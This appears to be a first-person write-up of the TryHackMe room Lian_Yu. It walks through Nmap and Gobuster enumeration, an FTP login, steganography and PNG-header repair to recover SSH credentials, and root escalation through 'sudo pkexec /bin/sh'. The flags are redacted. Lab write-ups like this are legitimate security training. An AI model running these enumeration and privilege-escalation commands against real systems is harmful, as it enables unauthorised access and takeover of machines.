\# TryHackMe Write-up – Lian\_Yu



\## 1. Lab Information



| Item                 | Details                                 |

| -------------------- | --------------------------------------- |

| Platform             | TryHackMe                               |

| Room                 | Lian\_Yu                                 |

| Target IP            | `10.48.183.2`                           |

| Attacker Machine     | Kali Linux                              |

| Target OS            | Linux (Debian-based)                    |

| FTP Service          | vsftpd 3.0.2                            |

| SSH Service          | OpenSSH 6.7p1                           |

| Web Server           | Apache                                  |

| Initial Access       | FTP Enumeration, Image Analysis and SSH |

| Privilege Escalation | Sudo Misconfiguration – pkexec          |



\---



\## 2. Initial Enumeration – Nmap



I started with an Nmap service and version detection scan to identify open ports and running services.



\*\*Command:\*\*



```bash

nmap -sC -sV 10.48.183.2

```



\*\*Discovered Services:\*\*



| Port | Service | Version       |

| ---- | ------- | ------------- |

| 21   | FTP     | vsftpd 3.0.2  |

| 22   | SSH     | OpenSSH 6.7p1 |

| 80   | HTTP    | Apache        |

| 111  | RPC     | rpcbind 2-4   |



\### Findings



\- FTP was running on port 21.

\- SSH was available on port 22.

\- An Apache web server was running on port 80.

\- RPC services were exposed on port 111.



I decided to investigate the web server and FTP service further.



\---



\## 3. Web Enumeration – Gobuster



I used Gobuster to discover hidden directories on the web server.



\*\*Command:\*\*



```bash

gobuster dir -u http://10.48.183.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

```



\*\*Discovered directory:\*\*



```text

/island/ (Status: 301)

```



I performed another directory scan against the discovered directory.



\*\*Command:\*\*



```bash

gobuster dir -u http://10.48.183.2/island/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 50

```



\*\*Result:\*\*



```text

/2100/ (Status: 301)

```



Next, I enumerated `/island/2100/` and searched for files with the `.ticket` extension.



\*\*Command:\*\*



```bash

gobuster dir -u http://10.48.183.2/island/2100/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 50 -x .ticket

```



\*\*Discovered file:\*\*



```text

green\_arrow.ticket (Status: 200)

```



This revealed an interesting ticket file that could contain useful information for further enumeration.



\---



\## 4. FTP Enumeration



I connected to the FTP service to investigate whether valid credentials were available.



\*\*Command:\*\*



```bash

ftp 10.48.183.2

```



I successfully authenticated using the username `vigilante`.



```text

230 Login successful.

```



I listed the available files:



```bash

ls -la

```



\*\*Discovered files:\*\*



```text

Leave\_me\_alone.png

Queen's\_Gambit.png

aa.jpg

.other\_user

.bash\_history

.bashrc

.bash\_logout

.profile

```



I downloaded the available files for further analysis.



\*\*Command:\*\*



```bash

mget \*

```



\### File Identification



I used the `file` command to identify the downloaded files.



```bash

file "Queen's\_Gambit.png"

file Leave\_me\_alone.png

file aa.jpg

```



\*\*Results:\*\*



\- `Queen's\_Gambit.png` – Valid PNG image.

\- `Leave\_me\_alone.png` – Identified as generic data.

\- `aa.jpg` – Valid JPEG image.



The unusual file identification of `Leave\_me\_alone.png` suggested that the file might have been modified or disguised.



\---



\## 5. Steganography and Hex Editor Analysis



I first investigated the JPEG image using Steghide to check for hidden information.



\*\*Command:\*\*



```bash

steghide extract -sf aa.jpg

```



After providing the passphrase, Steghide successfully extracted a hidden ZIP archive.



```text

wrote extracted data to "ss.zip".

```



The extracted archive was named:



```text

ss.zip

```



\### 5.1 Hex Editor Analysis



During further investigation, I examined `Leave\_me\_alone.png` using a hex editor.



The `file` command had identified it as generic data instead of a valid PNG image.



I opened the file in a hex editor and inspected its hexadecimal structure.



I discovered that the PNG file header had been modified.



The standard PNG file signature is:



```text

89 50 4E 47 0D 0A 1A 0A

```



I corrected the PNG header using the hex editor to restore the correct file signature.



After modifying the header, I was able to recover the image and continue investigating its contents.



This process helped me discover the information needed to proceed with the next stage of the machine.



\### 5.2 Credential Discovery



Through the image analysis and hex editing process, I recovered the information required for SSH authentication.



This provided the credentials needed to access the target machine as the user `slade`.



\---



\## 6. FTP Hidden Information – .other\_user



During further FTP enumeration, I also investigated a hidden file named `.other\_user`.



I examined its contents:



```bash

less .other\_user

```



The file contained information about Slade Wilson, also known as Deathstroke.



This provided a potential username for SSH authentication.



\*\*Identified username:\*\*



```text

slade

```



Combining the username discovery with the information recovered during image analysis helped me proceed with SSH authentication.



\---



\## 7. SSH Initial Access



Using the discovered username and recovered credentials, I connected to the target through SSH.



\*\*Command:\*\*



```bash

ssh slade@10.48.183.2

```



After providing the correct credentials, I successfully obtained a shell.



The terminal displayed:



```text

Way To SSH...

Loading.........Done..

Connecting To Lian\_Yu

```



I was now logged in as:



```text

slade@LianYu

```



I listed the contents of the home directory:



```bash

ls

```



The following file was present:



```text

user.txt

```



I retrieved its contents:



```bash

cat user.txt

```



\### User Flag



\\<details> \\<summary>Flag status\\</summary>



User flag successfully captured. The actual flag has been redacted from this public write-up.



\\</details>



\---



\## 8. Privilege Escalation – Sudo Enumeration



After obtaining initial access, I checked the sudo permissions assigned to the current user.



\*\*Command:\*\*



```bash

sudo -l

```



The output revealed:



```text

User slade may run the following commands on LianYu:



(root) PASSWD: /usr/bin/pkexec

```



This indicated that the `slade` user was allowed to execute `/usr/bin/pkexec` with root privileges through sudo.



\### 8.1 Understanding the Misconfiguration



`pkexec` is a utility associated with Polkit that allows authorized users to execute commands as another user.



The sudo configuration allowed `slade` to execute this utility as root.



This presented a potential privilege escalation opportunity.



\---



\## 9. GTFOBins – Privilege Escalation



After identifying the sudo misconfiguration, I referred to \[GTFOBins](https://gtfobins.github.io/) to investigate how the permitted binary could be used to obtain elevated privileges.



GTFOBins is a reference that documents how commonly available Unix binaries can be abused in misconfigured environments.



I located the relevant information for `pkexec` and used it to understand the available privilege escalation technique.



\### 9.1 Obtaining Root Access



I initially attempted to execute a shell directly through pkexec:



```bash

pkexec /bin/sh

```



However, this resulted in an authentication failure.



I then used sudo to execute pkexec with root privileges:



```bash

sudo pkexec /bin/sh

```



The command successfully provided a root shell.



I verified the current user:



```bash

whoami

```



\*\*Output:\*\*



```text

root

```



Successful privilege escalation was achieved.



\---



\## 10. Capturing the Root Flag



After obtaining root access, I listed the contents of the current directory.



```bash

ls

```



The following file was available:



```text

root.txt

```



I retrieved its contents:



```bash

cat root.txt

```



\### Root Flag



\\<details>

\\<summary>Flag status\\</summary>



Root flag successfully captured. The actual flag has been redacted from this public write-up.



\\</details>



\*\*Result:\*\* Root access successfully obtained and the root flag captured.



\---



\## 11. Key Findings



| Stage                | Finding                                                |

| -------------------- | ------------------------------------------------------ |

| Port Scanning        | FTP, SSH, HTTP and RPC services discovered             |

| Web Enumeration      | `/island/` and `/island/2100/` discovered              |

| File Enumeration     | `green\_arrow.ticket` discovered                        |

| FTP Access           | Successful login as `vigilante`                        |

| File Analysis        | Multiple image files downloaded                        |

| Steganography        | Hidden ZIP archive extracted from `aa.jpg`             |

| Hex Editor Analysis  | Modified PNG header identified and corrected           |

| User Enumeration     | `.other\_user` contained information about Slade Wilson |

| Credential Discovery | SSH credentials recovered through image analysis       |

| Initial Access       | Successful SSH login as `slade`                        |

| User Flag            | Successfully captured                                  |

| Privilege Escalation | Sudo permission allowed execution of `pkexec` as root  |

| GTFOBins             | Used as a reference for privilege escalation           |

| Final Access         | Root shell successfully obtained                       |

| Root Flag            | Successfully captured                                  |



\---



\## 12. Tools and References Used



| Tool       | Purpose                                     |

| ---------- | ------------------------------------------- |

| Nmap       | Network scanning and service enumeration    |

| Gobuster   | Directory and file enumeration              |

| FTP        | Accessing and downloading files             |

| `file`     | Identifying file types                      |

| Steghide   | Extracting hidden information from images   |

| Hex Editor | Inspecting and modifying file headers       |

| SSH        | Remote access to the Linux machine          |

| sudo       | Checking and using elevated privileges      |

| pkexec     | Executing commands with elevated privileges |

| GTFOBins   | Researching privilege escalation techniques |



\*\*Reference:\*\*



\- \[GTFOBins](https://gtfobins.github.io/)



\---



\## 13. Lessons Learned



Through this machine, I gained practical experience in:



1\. Performing network reconnaissance using Nmap.

2\. Enumerating web directories and discovering hidden files using Gobuster.

3\. Investigating FTP services and retrieving accessible files.

4\. Identifying suspicious files through file-type analysis.

5\. Extracting embedded data using Steghide.

6\. Inspecting and modifying hexadecimal file headers.

7\. Understanding the PNG file signature and file structure.

8\. Using discovered information to identify potential usernames and SSH credentials.

9\. Establishing SSH access to a Linux machine.

10\. Enumerating sudo permissions using `sudo -l`.

11\. Using GTFOBins to research binary abuse and privilege escalation.

12\. Obtaining and verifying root-level access.



\---



\## 14. Conclusion



The Lian\_Yu room provided practical experience in Linux enumeration, FTP investigation, steganography, hexadecimal file analysis, SSH authentication, and privilege escalation.



One of the most interesting parts of this machine was discovering that an image file had a modified PNG header. By investigating and correcting the hexadecimal header, I was able to recover the image and continue the credential discovery process.



The final privilege escalation stage demonstrated how incorrectly configured sudo permissions can allow a regular user to obtain root-level access through `pkexec`.



This machine improved my practical understanding of Linux enumeration, file analysis, credential discovery, and privilege escalation techniques.



\*\*Status: Machine Completed – User and Root Flags Captured.\*\*



\---



\## Disclaimer



This write-up is intended for educational purposes and documents my experience completing an authorized TryHackMe lab. All activities were performed within the TryHackMe environment.



The flags and sensitive credentials have been redacted from this public documentation.



